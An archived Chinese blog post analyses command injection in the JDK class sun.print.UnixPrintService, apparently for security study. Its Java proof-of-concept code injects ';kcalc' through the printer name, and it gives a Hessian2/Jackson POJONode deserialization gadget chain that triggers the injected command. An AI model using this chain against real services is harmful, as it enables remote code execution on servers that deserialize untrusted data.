---
title: 初探UnixPrintService
author: aecous
blog_name: Prove yourself
blog_url: https://aecous.github.io/
source_url: https://aecous.github.io/2023/10/01/%E5%88%9D%E6%8E%A2UnixPrintService
published_at: '2023-10-01'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 作为高贵的JDK自带getter，尽管他并没有继承Serializeable，但是仍可在hessian等依赖发挥作用。 该类在2022虎符CTF就已经被发现，但是网络上大部分的文章讲解都不是很细致，不过也确实没什么特别的，因为只在unix的JDK中存在，所以我就一直没有去细致了解，这几天搭建了Ubuntu的Java环境...
license: 版权归原作者所有
content_hash: sha256:03fc14acfcb59af1757e511e92ccb324b45b5c71cfaa88d1c9e600f9c071bff6
---

> **原文标题**：初探UnixPrintService
> **作者 / 博客**：aecous（[Prove yourself](https://aecous.github.io/)）
> **原文链接**：<https://aecous.github.io/2023/10/01/%E5%88%9D%E6%8E%A2UnixPrintService>
> **发布日期**：2023-10-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

作为高贵的JDK自带getter，尽管他并没有继承Serializeable，但是仍可在hessian等依赖发挥作用。
该类在2022虎符CTF就已经被发现，但是网络上大部分的文章讲解都不是很细致，不过也确实没什么特别的，因为只在unix的JDK中存在，所以我就一直没有去细致了解，这几天搭建了Ubuntu的Java环境，就调一遍学习学习

## 准备

配置linux的maven和java环境，要注意java的版本，在高版本UnixPrintService就被移除了

### maven

[Maven – Download Apache Maven](https://maven.apache.org/download.cgi)
[Linux环境安装maven以及仓库和国内镜像的配置_linux换mavn国内源-CSDN博客](https://blog.csdn.net/qq_37488998/article/details/111683904)
[linux安装maven及配置环境变量_linux系统下maven怎么配置的？-CSDN博客](https://blog.csdn.net/java_18945106612/article/details/90301821)

### jdk

[Java 存档下载 — Java SE 8 | Oracle 中国](https://www.oracle.com/cn/java/technologies/javase/javase8-archive-downloads.html)
[下载 IntelliJ IDEA – 领先的 Java 和 Kotlin IDE (jetbrains.com)](https://www.jetbrains.com/zh-cn/idea/download/?section=windows)

### 注意事项

配置完环境后启动idea，还需要指定idea中的maven与jdk
UnixPrintService是反编译的，想要查看具体源码可以去下载源码包

![Pasted image 20231001042751.png](./images/01.webp)

这里我找了很久，就放出来帮助大家防止踩坑了
[jdk8u/jdk8u/jdk: ec41773b9ff2 (openjdk.org)](https://hg.openjdk.org/jdk8u/jdk8u/jdk/rev/ec41773b9ff2)选择左边的下载方式即可
UnixPrintService源码在jdk-ec41773b9ff2\src\solaris\classes\sun目录中，在idea中添加源路径

![Pasted image 20231001043120.png](./images/02.webp)

可以看见真实源码了

![Pasted image 20231001043224.png](./images/03.webp)

## 分析

![Pasted image 20231001043414.png](./images/04.webp)

该类的构造函数没有使用public与static修饰，所以只能通过使用反射去实例化该类

```java
import sun.print.UnixPrintService;
import java.lang.reflect.Constructor;

public class unix {
    public static void main(String[] args) throws Exception{
        Constructor unixPrintServiceConstructor = UnixPrintService.class.getDeclaredConstructor(String.class);
        unixPrintServiceConstructor.setAccessible(true);
        UnixPrintService o = (UnixPrintService) unixPrintServiceConstructor.newInstance(";kcalc");
        System.out.println(o);
    }
}
```

![Pasted image 20231001043836.png](./images/05.webp)

我们知道该类中存在getter，所以我们关注一下get开头的函数，筛选一下

![Pasted image 20231001043921.png](./images/06.webp)

![Pasted image 20231001043938.png](./images/07.webp)

![Pasted image 20231001044004.png](./images/08.webp)

![Pasted image 20231001044024.png](./images/09.webp)

![Pasted image 20231001044042.png](./images/10.webp)

![Pasted image 20231001044127.png](./images/11.webp)

可以看见都会将printer参数拼接进command中并调用PrintServiceLookupProvider进行执行，而printer是实例化时可控的参数，我们就可以通过控制该参数来造成命令注入

我们来测试一下，注意这些函数都是私有函数，所以只能通过反射去调用

```java
import sun.print.UnixPrintService;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;

public class unix {
    public static void main(String[] args) throws Exception{
        Constructor unixPrintServiceConstructor = UnixPrintService.class.getDeclaredConstructor(String.class);
        unixPrintServiceConstructor.setAccessible(true);
        UnixPrintService o = (UnixPrintService) unixPrintServiceConstructor.newInstance(";kcalc");
        System.out.println(o);

        Method getPrinterIsAcceptingJobsSysVS = o.getClass().getDeclaredMethod("getPrinterIsAcceptingJobsSysV");
        getPrinterIsAcceptingJobsSysVS.setAccessible(true);
        getPrinterIsAcceptingJobsSysVS.invoke(o);
    }
}
```

成功执行

![Pasted image 20231001044546.png](./images/12.webp)

## 结合其他依赖的拓展

### Hessian

在Hessian2的反序列化中，可以对没有继承序列化接口的类进行序列化和反序列化，并且还爆出过一个CVE漏洞，可以通过except去触发任意类的toString方法，这里可以我们可以去配合jackson的tostring链进行一个攻击，具体可以去看我之前写的hessian

```
Hessian2.readObject
	POJONode.toString
		UnixPrintService.getter
```

```java
import com.fasterxml.jackson.databind.node.POJONode;
import sec.tools;
import sun.print.UnixPrintService;
import java.lang.reflect.Constructor;

public class jackson_unix {
    public static void main(String[] args) throws Exception {
        tools.overrideJackson();

        Constructor unixPrintServiceConstructor = UnixPrintService.class.getDeclaredConstructor(String.class);
        unixPrintServiceConstructor.setAccessible(true);
        UnixPrintService o = (UnixPrintService) unixPrintServiceConstructor.newInstance(";kcalc");

        POJONode jsonNodes = new POJONode(o);

        byte[] bytes = tools.Hessian2_toString_serialize(jsonNodes);
        tools.Hessian2_Deserial(bytes);
    }
}
```

![Pasted image 20231001045935.png](./images/13.webp)

注意：因为UnixPrintService中存在多个getter，所以会执行多次

## 结尾

学习了一下发现，该类的利用面其实并不多？难怪很少有人写文章，本来还想和其他的依赖联动一下，发现除了hessian好像也没什么了，以后想起来再说吧
